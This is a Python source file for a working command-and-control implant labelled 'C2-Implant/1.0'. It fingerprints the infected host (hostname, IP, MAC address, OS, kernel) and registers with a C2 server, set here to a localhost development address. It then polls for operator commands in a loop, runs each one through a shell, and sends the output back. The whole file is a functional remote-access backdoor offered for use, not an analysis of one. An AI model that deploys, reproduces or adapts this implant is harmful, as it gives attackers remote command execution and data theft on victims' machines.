import requests
import time
import platform
import uuid
import socket
import json
import subprocess
import os
import sys

# Configuration
C2_URL = "http://127.0.0.1:8001/api/v1" # Adjusted for php artisan serve port 8001
SLEEP_TIME = 5
AGENT_UUID_FILE = "agent.id"

class Agent:
    def __init__(self):
        self.uuid = self.get_or_create_uuid()
        self.hostname = socket.gethostname()
        self.ip_address = socket.gethostbyname(self.hostname)
        self.os = f"{platform.system()} {platform.release()}"
        self.arch = platform.machine()
        self.headers = {
            'Content-Type': 'application/json',
            'Accept': 'application/json',
            'User-Agent': 'C2-Implant/1.0'
        }

    def get_or_create_uuid(self):
        if os.path.exists(AGENT_UUID_FILE):
            with open(AGENT_UUID_FILE, 'r') as f:
                return f.read().strip()
        new_uuid = str(uuid.uuid4())
        with open(AGENT_UUID_FILE, 'w') as f:
            f.write(new_uuid)
        return new_uuid

    def register(self):
        print(f"[*] Registering agent {self.uuid}...")
        payload = {
            "uuid": self.uuid,
            "hostname": self.hostname,
            "ip_address": self.ip_address,
            "os": self.os,
            "architecture": self.arch,
            "mac_address": ':'.join(['{:02X}'.format((uuid.getnode() >> ele) & 0xff) for ele in range(0,8*6,8)][::-1]),
            "kernel_version": platform.version(),
            "agent_version": "1.0",
            "agent_name": f"implant-{self.hostname}",
            "country": "Unknown", # GeoIP placeholder
            "city": "Unknown"
        }
        
        try:
            # Note: Using /agent/register endpoint
            response = requests.post(f"{C2_URL}/agent/register", json=payload, headers=self.headers)
            if response.status_code in [200, 201]:
                print("[+] Registration successful.")
                return True
            elif response.status_code in [400, 422]:
                print(f"[*] Agent already registered (Status {response.status_code}).")
                return True
            else:
                print(f"[-] Registration failed: {response.status_code} - {response.text}")
                return False
        except Exception as e:
            print(f"[-] Error connecting to C2: {e}")
            return False

    def checkin(self):
        print(f"[*] Checking in...")
        payload = {"uuid": self.uuid}
        try:
            # Note: Using /agent/checkin endpoint
            response = requests.post(f"{C2_URL}/agent/checkin", json=payload, headers=self.headers)
            if response.status_code == 200:
                data = response.json()
                if data.get('status') == 200:
                    commands = data.get('data', {}).get('commands', [])
                    for cmd in commands:
                        self.process_command(cmd)
                else:
                    print(f"[-] Checkin error: {data.get('message')}")
            else:
                print(f"[-] Checkin failed: {response.status_code}")
        except Exception as e:
            print(f"[-] Connection error: {e}")

    def process_command(self, cmd_data):
        cmd_id = cmd_data['id']
        command = cmd_data['command']
        print(f"[*] Executing command {cmd_id}: {command}")
        
        try:
            output = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
            output_str = output.decode('utf-8')
            status = 'executed'
        except subprocess.CalledProcessError as e:
            output_str = e.output.decode('utf-8') if e.output else str(e)
            status = 'error'
        except Exception as e:
            output_str = str(e)
            status = 'error'

        self.submit_result(cmd_id, output_str, status)

    def submit_result(self, cmd_id, output, status):
        print(f"[*] Submitting result for {cmd_id}...")
        payload = {
            "id": cmd_id,
            "output": output,
            "status": status,
            "error_message": output if status == 'error' else None
        }
        try:
            requests.post(f"{C2_URL}/commands/result", json=payload, headers=self.headers)
            print("[+] Result submitted.")
        except Exception as e:
            print(f"[-] Failed to submit result: {e}")

    def run(self):
        if not self.register():
            print("[-] Retrying registration in 10s...")
            time.sleep(10)
            if not self.register():
                print("[-] Fatal: Could not register.")
                return

        while True:
            self.checkin()
            time.sleep(SLEEP_TIME)

if __name__ == "__main__":
    agent = Agent()
    agent.run()
